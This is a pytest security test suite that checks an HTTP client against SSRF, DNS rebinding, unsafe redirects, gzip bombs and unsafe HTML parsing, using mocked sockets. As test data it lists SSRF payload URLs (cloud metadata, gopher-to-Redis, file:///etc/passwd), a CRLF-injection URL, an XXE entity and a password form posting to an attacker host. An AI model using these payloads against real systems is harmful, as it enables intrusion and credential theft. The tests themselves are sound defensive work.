"""Comprehensive Block 8 SSRF, DNS-rebinding, redirect, HTTP-bomb, and HTML-safety security tests.

Covers Sections 18.1, 18.2, 18.3, 18.4, and 18.5 strictly offline using mocked/instrumented
network primitives so zero real outbound connections are ever attempted.
"""

from __future__ import annotations

import gzip
import os
import socket
from collections.abc import Iterator
from typing import Any

import httpcore
import pytest

from backend.app.security.destination_policy import (
    DestinationPolicyError,
    validate_active_destination,
)
from backend.app.security.dns_safety import (
    PinnedDestination,
    RestrictedDestinationError,
    resolve_and_pin_destination,
)
from backend.app.security.ip_address_validator import validate_ip_address
from backend.app.security.pinned_transport import PinnedNetworkBackend
from backend.app.security.response_limits import (
    ResponseLimitExceededError,
    read_bounded_stream,
    validate_response_headers,
)
from backend.app.security.safe_http_client import SafeHTTPClient, SingleHopFetchResult
from backend.app.services.live_security.html_inspection_service import (
    SafeHTMLInspectionService,
    inspect_static_html_bytes,
)

# ===========================================================================
# Helpers: Deterministic in-memory HTTP/1.1 NetworkStream for PinnedBackend
# ===========================================================================


class _MockHTTPStream(httpcore.NetworkStream):
    """In-memory raw HTTP/1.1 byte stream verifying pinned TCP connections without real sockets."""

    def __init__(self, raw_http_response: bytes) -> None:
        self._buf = raw_http_response
        self._pos = 0
        self.closed = False

    def read(self, max_bytes: int, timeout: float | None = None) -> bytes:
        _ = timeout
        if self._pos >= len(self._buf):
            return b""
        chunk = self._buf[self._pos : self._pos + max_bytes]
        self._pos += len(chunk)
        return chunk

    def write(self, buffer: bytes, timeout: float | None = None) -> None:
        _ = (buffer, timeout)

    def close(self) -> None:
        self.closed = True

    def start_tls(
        self,
        ssl_context: Any,
        server_hostname: str | None = None,
        timeout: float | None = None,
    ) -> httpcore.NetworkStream:
        _ = (ssl_context, server_hostname, timeout)
        return self

    def get_extra_info(self, info: str) -> Any:
        return None


def _make_raw_http_response(
    status: int = 200,
    reason: str = "OK",
    headers: dict[str, str] | None = None,
    body: bytes = b"<html><title>Test</title></html>",
) -> bytes:
    hdrs = {"Content-Type": "text/html; charset=utf-8", "Content-Length": str(len(body))}
    if headers:
        hdrs.update(headers)
    head = f"HTTP/1.1 {status} {reason}\r\n" + "".join(f"{k}: {v}\r\n" for k, v in hdrs.items()) + "\r\n"
    return head.encode("ascii") + body


def _always_public_dns(hostname: str, q_timeout: float, total_timeout: float) -> list[str]:
    _ = (hostname, q_timeout, total_timeout)
    return ["93.184.216.34"]


def _make_pinned(url: str, ip: str = "93.184.216.34") -> PinnedDestination:
    target = validate_active_destination(url)
    return PinnedDestination(
        target=target,
        pinned_ip=ip,
        ip_family=socket.AF_INET6 if ":" in ip else socket.AF_INET,
        validated_ips=(ip,),
        resolved_at_utc="2026-11-20T10:00:00+00:00",
        resolution_latency_ms=1.0,
    )


# ===========================================================================
# 18.1 SSRF PREVENTION TESTS — ZERO SOCKET CONNECTIONS ON RESTRICTED TARGETS
# ===========================================================================


@pytest.mark.security
@pytest.mark.parametrize(
    "blocked_url",
    [
        "http://127.0.0.1/",
        "http://localhost/",
        "http://sub.localhost/",
        "http://10.0.0.1/",
        "http://172.16.0.1/",
        "http://172.31.255.254/",
        "http://192.168.1.1/",
        "http://169.254.169.254/latest/meta-data/",
        "http://100.64.0.1/",
        "http://0.0.0.0/",
        "http://[::1]/",
        "http://[fc00::1]/",
        "http://[fd12:3456:789a::1]/",
        "http://[fe80::1]/",
        "http://[::ffff:127.0.0.1]/",
        "http://[::ffff:169.254.169.254]/",
        "http://metadata.google.internal/computeMetadata/v1/",
        "http://metadata.goog/",
        "http://service.local/",
        "http://db.internal/",
        "http://corp.lan/",
        "http://host.home.arpa/",
        "http://intranet/",
        "http://0177.0.0.1/",
        "http://0x7f000001/",
        "http://2130706433/",
        "http://127.1/",
        "http://[fe80::1%25eth0]/",
        "https://example.com:8443/",
        "http://example.com:8080/",
        "http://example.com:443/",
        "https://example.com:80/",
        "gopher://127.0.0.1:6379/_INFO",
        "file:///etc/passwd",
        "ws://example.com/socket",
        "wss://example.com/socket",
        "ftp://example.com/file",
        "https://evil.example\\@trusted.example/",
        "https://user:pass@example.com/",
        "https://example.com/\r\nInjected: 1",
    ],
)
def test_ssrf_targets_blocked_before_any_socket_connect(blocked_url: str) -> None:
    """Every restricted IP, metadata host, obfuscated IP, bad port, or bad scheme must fail with zero socket connects."""
    socket_attempts: list[tuple[str, int]] = []

    def _forbid_socket(ip_family: int, ip: str, port: int, timeout: float | None) -> Any:
        _ = (ip_family, timeout)
        socket_attempts.append((ip, port))
        raise AssertionError(f"Socket connection must NEVER be attempted for {blocked_url}")

    client = SafeHTTPClient(socket_connector=_forbid_socket)
    with pytest.raises((DestinationPolicyError, RestrictedDestinationError)):
        client.fetch_single_url(blocked_url)

    assert socket_attempts == []


@pytest.mark.security
@pytest.mark.parametrize(
    ("raw_ip", "expected_allowed"),
    [
        ("93.184.216.34", True),
        ("1.1.1.1", True),
        ("2606:2800:220:1:248:1893:25c8:1946", True),
        ("127.0.0.1", False),
        ("10.1.2.3", False),
        ("172.16.5.4", False),
        ("192.168.0.1", False),
        ("100.64.0.10", False),
        ("169.254.169.254", False),
        ("192.0.2.1", False),
        ("198.18.0.1", False),
        ("224.0.0.1", False),
        ("240.0.0.1", False),
        ("255.255.255.255", False),
        ("::1", False),
        ("::", False),
        ("fc00::1", False),
        ("fe80::1", False),
        ("ff02::1", False),
        ("64:ff9b::127.0.0.1", False),
        ("2002:7f00:0001::1", False),
        ("2001:db8::1", False),
        ("::ffff:127.0.0.1", False),
        ("fe80::1%eth0", False),
        ("0177.0.0.1", False),
        ("0x7f000001", False),
        ("2130706433", False),
    ],
)
def test_ip_validator_global_only_matrix(raw_ip: str, expected_allowed: bool) -> None:
    """Confirm strict global-only IPv4/IPv6 validation rejects every reserved/private/obfuscated range."""
    verdict = validate_ip_address(raw_ip)
    assert verdict.is_allowed_public is expected_allowed


@pytest.mark.security
def test_mixed_public_and_private_dns_answers_rejected_entirely() -> None:
    """If DNS returns both a public IP and ANY private/loopback IP, reject the entire lookup."""
    target = validate_active_destination("https://dual-answer.example/")

    with pytest.raises(RestrictedDestinationError) as exc_info:
        resolve_and_pin_destination(
            target,
            address_resolver=lambda host, q, t: ["93.184.216.34", "10.0.0.5"],
        )
    assert exc_info.value.reason_code == "MIXED_RESTRICTED_DNS_ANSWERS"

    with pytest.raises(RestrictedDestinationError) as exc_v6:
        resolve_and_pin_destination(
            target,
            address_resolver=lambda host, q, t: ["2606:2800:220:1:248:1893:25c8:1946", "::1"],
        )
    assert exc_v6.value.reason_code == "MIXED_RESTRICTED_DNS_ANSWERS"


# ===========================================================================
# 18.2 DNS REBINDING PROOF (CONNECTION-LEVEL) & PROXY BYPASS PROOF
# ===========================================================================


@pytest.mark.security
def test_dns_rebinding_prevented_at_connection_layer_and_proxies_ignored(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Prove connect-time socket uses ONLY the pre-validated pinned IP and never re-resolves DNS or uses proxies."""
    # Set malicious proxy env vars to prove SafeHTTPClient ignores system proxies completely
    monkeypatch.setenv("HTTP_PROXY", "http://127.0.0.1:8888")
    monkeypatch.setenv("HTTPS_PROXY", "http://127.0.0.1:8888")
    monkeypatch.setenv("ALL_PROXY", "http://127.0.0.1:8888")

    # Simulate classic DNS rebinding: 1st query -> public IP; 2nd query -> 127.0.0.1
    dns_calls = 0

    def _rebinding_dns(hostname: str, q_timeout: float, total_timeout: float) -> list[str]:
        nonlocal dns_calls
        _ = (hostname, q_timeout, total_timeout)
        dns_calls += 1
        return ["93.184.216.34"] if dns_calls == 1 else ["127.0.0.1"]

    # Forbid OS-level DNS resolution at connect time to prove zero second DNS lookup occurs!
    def _forbid_getaddrinfo(*args: Any, **kwargs: Any) -> Any:
        raise AssertionError("OS socket.getaddrinfo must NEVER be invoked during pinned TCP connect!")

    monkeypatch.setattr(socket, "getaddrinfo", _forbid_getaddrinfo)

    connected_sockets: list[tuple[str, int]] = []

    def _instrumented_connector(
        ip_family: int, ip: str, port: int, timeout: float | None
    ) -> httpcore.NetworkStream:
        _ = (ip_family, timeout)
        connected_sockets.append((ip, port))
        return _MockHTTPStream(_make_raw_http_response(body=b"<html><title>Pinned OK</title></html>"))

    client = SafeHTTPClient(
        address_resolver=_rebinding_dns,
        socket_connector=_instrumented_connector,
    )
    res = client.fetch_single_url("https://rebind-target.example/page")

    assert res.status_code == 200
    assert dns_calls == 1
    assert connected_sockets == [("93.184.216.34", 443)]
    assert len(res.connected_endpoints) == 1
    assert res.connected_endpoints[0].pinned_ip == "93.184.216.34"
    assert res.connected_endpoints[0].port == 443
    assert all(ip != "127.0.0.1" for ip, _ in connected_sockets)
    assert os.environ.get("HTTPS_PROXY") == "http://127.0.0.1:8888"  # Still ignored!

    # Also verify PinnedNetworkBackend refuses any mismatched host/port outright
    pinned = _make_pinned("https://rebind-target.example/page", ip="93.184.216.34")
    backend = PinnedNetworkBackend(pinned, socket_connector=_instrumented_connector)
    with pytest.raises(RestrictedDestinationError, match="Blocked mismatched connection target"):
        backend.connect_tcp("other-host.example", 443)


@pytest.mark.security
def test_dns_rebinding_between_redirect_hops_is_blocked() -> None:
    """If hop 1 redirects to a hostname that rebinds to 127.0.0.1 on hop 2, hop 2 is blocked before connecting."""
    dns_lookup_counts: dict[str, int] = {}
    connected_sockets: list[tuple[str, int]] = []

    def _dns_resolver(hostname: str, q_timeout: float, total_timeout: float) -> list[str]:
        _ = (q_timeout, total_timeout)
        dns_lookup_counts[hostname] = dns_lookup_counts.get(hostname, 0) + 1
        if hostname == "start.example":
            return ["93.184.216.34"]
        # Second hop resolves to loopback (rebinding attack)
        return ["127.0.0.1"]

    def _connector(
        ip_family: int, ip: str, port: int, timeout: float | None
    ) -> httpcore.NetworkStream:
        _ = (ip_family, timeout)
        connected_sockets.append((ip, port))
        return _MockHTTPStream(
            _make_raw_http_response(
                status=302,
                reason="Found",
                headers={"Location": "https://rebound-hop.example/internal"},
                body=b"",
            )
        )

    client = SafeHTTPClient(address_resolver=_dns_resolver, socket_connector=_connector)
    chain = client.fetch_with_manual_redirects("https://start.example/", read_final_body=False)

    assert chain.ok is False
    assert chain.blocked_destination is True
    assert connected_sockets == [("93.184.216.34", 443)]
    assert ("127.0.0.1", 443) not in connected_sockets


# ===========================================================================
# 18.3 REDIRECT SECURITY TESTS
# ===========================================================================


@pytest.mark.security
def test_redirect_valid_single_and_multihop_and_cross_domain() -> None:
    """Single and multi-hop public redirects succeed cleanly with accurate hop tracking."""
    responses = {
        "https://short.example/go": (301, {"location": "https://mid.example/step"}, b""),
        "https://mid.example/step": (302, {"location": "https://final.example/landing"}, b""),
        "https://final.example/landing": (200, {"content-type": "text/html"}, b"<html><title>Final</title></html>"),
    }

    def _hop_exec(
        pinned: PinnedDestination,
        method: str,
        headers: dict[str, str],
        body_in: bytes | None,
        read_body: bool,
        timeout: float,
        max_wire: int,
        max_decomp: int,
    ) -> SingleHopFetchResult:
        _ = (method, headers, body_in, read_body, timeout, max_wire, max_decomp)
        status, hdrs, body = responses[pinned.target.canonical_url]
        return SingleHopFetchResult(
            target=pinned.target,
            pinned=pinned,
            status_code=status,
            headers=hdrs,
            body=body,
            wire_bytes_read=len(body),
            decompressed_bytes=len(body),
            latency_ms=1.0,
        )

    client = SafeHTTPClient(address_resolver=_always_public_dns, hop_executor=_hop_exec)
    chain = client.fetch_with_manual_redirects("https://short.example/go", read_final_body=True)

    assert chain.ok is True
    assert chain.redirect_count == 2
    assert chain.crossed_registrable_domain is True
    assert chain.https_downgrade_detected is False
    assert chain.final_target is not None
    assert chain.final_target.hostname == "final.example"
    assert chain.final_status_code == 200


@pytest.mark.security
def test_redirect_loop_and_max_hops_and_https_downgrade() -> None:
    """Verify redirect loop detection, max-5 hop cap, and HTTPS->HTTP downgrade detection."""
    # 1. Loop: A -> B -> A
    loop_map = {
        "https://a.example/": (302, {"location": "https://b.example/"}),
        "https://b.example/": (302, {"location": "https://a.example/"}),
    }

    def _loop_exec(pinned: PinnedDestination, *args: Any) -> SingleHopFetchResult:
        _ = args
        st, hdrs = loop_map[pinned.target.canonical_url]
        return SingleHopFetchResult(
            target=pinned.target, pinned=pinned, status_code=st, headers=hdrs, body=b""
        )

    chain_loop = SafeHTTPClient(
        address_resolver=_always_public_dns, hop_executor=_loop_exec
    ).fetch_with_manual_redirects("https://a.example/")
    assert chain_loop.ok is False
    assert chain_loop.redirect_loop_detected is True
    assert chain_loop.error_code == "REDIRECT_LOOP_DETECTED"

    # 2. Exceeding max 5 redirects
    def _many_exec(pinned: PinnedDestination, *args: Any) -> SingleHopFetchResult:
        _ = args
        url = pinned.target.canonical_url
        hop_num = int(url.rstrip("/").split("/")[-1]) if url[-1].isdigit() else 0
        return SingleHopFetchResult(
            target=pinned.target,
            pinned=pinned,
            status_code=302,
            headers={"location": f"https://chain.example/{hop_num + 1}"},
            body=b"",
        )

    chain_max = SafeHTTPClient(
        address_resolver=_always_public_dns, hop_executor=_many_exec, max_redirects=5
    ).fetch_with_manual_redirects("https://chain.example/0")
    assert chain_max.ok is False
    assert chain_max.redirect_limit_exceeded is True
    assert chain_max.error_code == "REDIRECT_LIMIT_EXCEEDED"

    # 3. HTTPS -> HTTP downgrade
    dg_map = {
        "https://secure.example/": (302, {"location": "http://plain.example/login"}, b""),
        "http://plain.example/login": (200, {"content-type": "text/html"}, b"<html></html>"),
    }

    def _dg_exec(pinned: PinnedDestination, *args: Any) -> SingleHopFetchResult:
        _ = args
        st, hdrs, body = dg_map[pinned.target.canonical_url]
        return SingleHopFetchResult(
            target=pinned.target, pinned=pinned, status_code=st, headers=hdrs, body=body
        )

    chain_dg = SafeHTTPClient(
        address_resolver=_always_public_dns, hop_executor=_dg_exec
    ).fetch_with_manual_redirects("https://secure.example/")
    assert chain_dg.ok is True
    assert chain_dg.https_downgrade_detected is True
    assert chain_dg.final_target is not None
    assert chain_dg.final_target.scheme == "http"


@pytest.mark.security
@pytest.mark.parametrize(
    "malicious_location",
    [
        "http://127.0.0.1/admin",
        "http://localhost/secret",
        "http://10.0.0.1/internal",
        "http://[::1]/loopback",
        "http://169.254.169.254/latest/meta-data/",
        "file:///etc/passwd",
        "gopher://127.0.0.1:6379/",
        "https://evil.example:8443/steal",
        "http://bad..host/",
    ],
)
def test_redirect_to_restricted_target_blocked_immediately(malicious_location: str) -> None:
    """Any redirect Location pointing to private/metadata/loopback/bad-port/bad-scheme is blocked pre-connect."""
    called_urls: list[str] = []

    def _hop_exec(pinned: PinnedDestination, *args: Any) -> SingleHopFetchResult:
        _ = args
        called_urls.append(pinned.target.canonical_url)
        return SingleHopFetchResult(
            target=pinned.target,
            pinned=pinned,
            status_code=302,
            headers={"location": malicious_location},
            body=b"",
        )

    chain = SafeHTTPClient(
        address_resolver=_always_public_dns, hop_executor=_hop_exec
    ).fetch_with_manual_redirects("https://public.example/")
    assert chain.ok is False
    assert chain.blocked_destination is True or chain.error_code == "INVALID_URL"
    assert chain.hops and chain.hops[0].blocked is True
    # Only the initial public URL was ever fetched; the restricted redirect destination was NEVER contacted
    assert called_urls == ["https://public.example/"]


# ===========================================================================
# 18.4 HTTP RESPONSE SAFETY & COMPRESSION BOMB TESTS
# ===========================================================================


@pytest.mark.security
def test_http_response_limits_content_length_streaming_headers_and_gzip_bomb() -> None:
    """Verify Content-Length cap, chunked streaming cap, header cap, and incremental gzip bomb abort."""
    # 1. Oversized declared Content-Length (> 512 KiB)
    with pytest.raises(ResponseLimitExceededError) as exc_cl:
        validate_response_headers(
            [(b"content-length", str(600 * 1024).encode("ascii"))],
            max_wire_bytes=512 * 1024,
        )
    assert exc_cl.value.reason_code == "RESPONSE_BODY_TOO_LARGE"

    # 2. Oversized header count AND oversized total header bytes
    huge_headers = [(f"x-hdr-{i}".encode(), b"v" * 200) for i in range(120)]
    with pytest.raises(ResponseLimitExceededError) as exc_hdr:
        validate_response_headers(huge_headers)
    assert exc_hdr.value.reason_code == "TOO_MANY_RESPONSE_HEADERS"

    wide_headers = [(b"x-wide", b"v" * 40_000)]
    with pytest.raises(ResponseLimitExceededError) as exc_wide:
        validate_response_headers(wide_headers)
    assert exc_wide.value.reason_code == "RESPONSE_HEADERS_TOO_LARGE"

    # 3. Oversized chunked stream without Content-Length
    def _oversized_stream() -> Iterator[bytes]:
        for _ in range(100):
            yield b"A" * 16_384

    with pytest.raises(ResponseLimitExceededError) as exc_wire:
        read_bounded_stream(_oversized_stream(), max_wire_bytes=64_000, max_decompressed_bytes=128_000)
    assert exc_wire.value.reason_code == "RESPONSE_BODY_TOO_LARGE"

    # 4. Gzip compression bomb: ~3 KiB compressed expanding to 2 MiB (> 1 MiB limit)
    bomb_plain = b"0" * (2 * 1024 * 1024)
    bomb_gzip = gzip.compress(bomb_plain, compresslevel=9)
    assert len(bomb_gzip) < 10_000  # Tiny on wire, huge when decompressed!

    def _bomb_chunks() -> Iterator[bytes]:
        step = 512
        for i in range(0, len(bomb_gzip), step):
            yield bomb_gzip[i : i + step]

    with pytest.raises(ResponseLimitExceededError) as exc_bomb:
        read_bounded_stream(
            _bomb_chunks(),
            content_encoding="gzip",
            max_wire_bytes=512 * 1024,
            max_decompressed_bytes=1024 * 1024,
        )
    assert exc_bomb.value.reason_code == "DECOMPRESSED_BODY_TOO_LARGE"


# ===========================================================================
# 18.5 SAFE STATIC HTML INSPECTION TESTS (ZERO JS / ZERO XXE / ZERO STORAGE)
# ===========================================================================


@pytest.mark.security
def test_static_html_inspection_forms_xxe_hidden_secrets_and_no_subresource_fetch(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Verify static HTML parsing extracts safe signals without JS, XXE, sub-resource fetches, or raw retention."""
    # Guarantee ZERO network or socket activity during HTML parsing
    def _forbid(*args: Any, **kwargs: Any) -> Any:
        raise AssertionError("HTML parser must NEVER open sockets or fetch sub-resources!")

    monkeypatch.setattr(socket, "getaddrinfo", _forbid)
    monkeypatch.setattr(socket, "create_connection", _forbid)

    # 1. Normal same-domain login form + hidden secret + external iframe/script + internal img + XXE DTD
    html_sample = b"""<!DOCTYPE foo [
        <!ENTITY xxe SYSTEM "file:///etc/passwd">
    ]>
    <html>
      <head>
        <title>Account Sign In &xxe;</title>
        <meta name="description" content="Sign in safely">
        <link rel="canonical" href="https://portal.example/login">
        <script src="https://cdn.other.example/app.js"></script>
        <script>fetch("http://127.0.0.1:8000/internal");</script>
      </head>
      <body>
        <img src="http://169.254.169.254/latest/meta-data/" />
        <iframe src="https://embed.thirdparty.example/frame"></iframe>
        <form action="/authenticate" method="POST">
          <input type="hidden" name="csrf" value="TOP_SECRET_HIDDEN_VALUE_999" />
          <input type="email" name="user" />
          <input type="password" name="pw" />
        </form>
      </body>
    </html>"""

    res = inspect_static_html_bytes(
        html_sample,
        base_url="https://portal.example/login",
        base_hostname="portal.example",
        base_registrable_domain="portal.example",
        content_type="text/html",
        wire_bytes_read=len(html_sample),
        decompressed_bytes=len(html_sample),
        latency_ms=2.0,
    )
    assert res.status == "inspected"
    assert res.raw_html_retained is False
    assert res.javascript_executed is False
    assert res.external_resources_fetched is False
    assert res.form_count == 1
    assert res.password_input_count == 1
    assert res.hidden_input_count == 1
    assert res.external_form_action_count == 0
    assert "cdn.other.example" in res.external_script_hostnames
    assert "embed.thirdparty.example" in res.external_iframe_hostnames
    # Secret hidden input value and /etc/passwd must NEVER appear in serialized output
    serialized = res.model_dump_json()
    assert "TOP_SECRET_HIDDEN_VALUE_999" not in serialized
    assert "root:" not in serialized

    # Normal login form posting to same domain must map to NEUTRAL evidence (never suspicious alone!)
    ev_normal = SafeHTMLInspectionService.to_evidence_item(res)
    assert ev_normal is not None
    assert ev_normal.reason_code == "HTML_LOGIN_FORM_PRESENT"
    assert ev_normal.direction == "neutral"

    # 2. Password form posting to a different external domain -> concerning evidence
    ext_html = b"""<html><body>
      <form action="https://harvest.attacker.example/steal" method="post">
        <input type="password" name="pwd">
      </form>
    </body></html>"""
    res_ext = inspect_static_html_bytes(
        ext_html,
        base_url="https://fake-portal.example/login",
        base_hostname="fake-portal.example",
        base_registrable_domain="fake-portal.example",
        content_type="text/html",
        wire_bytes_read=len(ext_html),
        decompressed_bytes=len(ext_html),
        latency_ms=1.5,
    )
    assert res_ext.external_form_action_count == 1
    assert "harvest.attacker.example" in res_ext.external_form_hostnames
    ev_ext = SafeHTMLInspectionService.to_evidence_item(res_ext)
    assert ev_ext is not None
    assert ev_ext.reason_code == "HTML_SUSPICIOUS_EXTERNAL_CREDENTIAL_FORM"
    assert ev_ext.direction == "concerning"

    # 3. Malformed HTML handled gracefully + non-HTML content skipped cleanly
    malformed = b"<html><title>Broken<form action='///bad'><input type=password"
    res_bad = inspect_static_html_bytes(
        malformed,
        base_url="https://broken.example/",
        base_hostname="broken.example",
        base_registrable_domain="broken.example",
        content_type="text/html",
        wire_bytes_read=len(malformed),
        decompressed_bytes=len(malformed),
        latency_ms=1.0,
    )
    assert res_bad.status == "inspected"

    # 4. Non-HTML content-type skipped by SafeHTMLInspectionService
    def _pdf_hop(pinned: PinnedDestination, *args: Any) -> SingleHopFetchResult:
        _ = args
        return SingleHopFetchResult(
            target=pinned.target,
            pinned=pinned,
            status_code=200,
            headers={"content-type": "application/pdf"},
            body=b"%PDF-1.7 fake",
            wire_bytes_read=13,
            decompressed_bytes=13,
        )

    html_svc = SafeHTMLInspectionService(
        http_client=SafeHTTPClient(address_resolver=_always_public_dns, hop_executor=_pdf_hop)
    )
    pdf_res, _ = html_svc.inspect_url("https://docs.example/report.pdf")
    assert pdf_res.status == "non_html_content"
    assert pdf_res.content_type == "application/pdf"
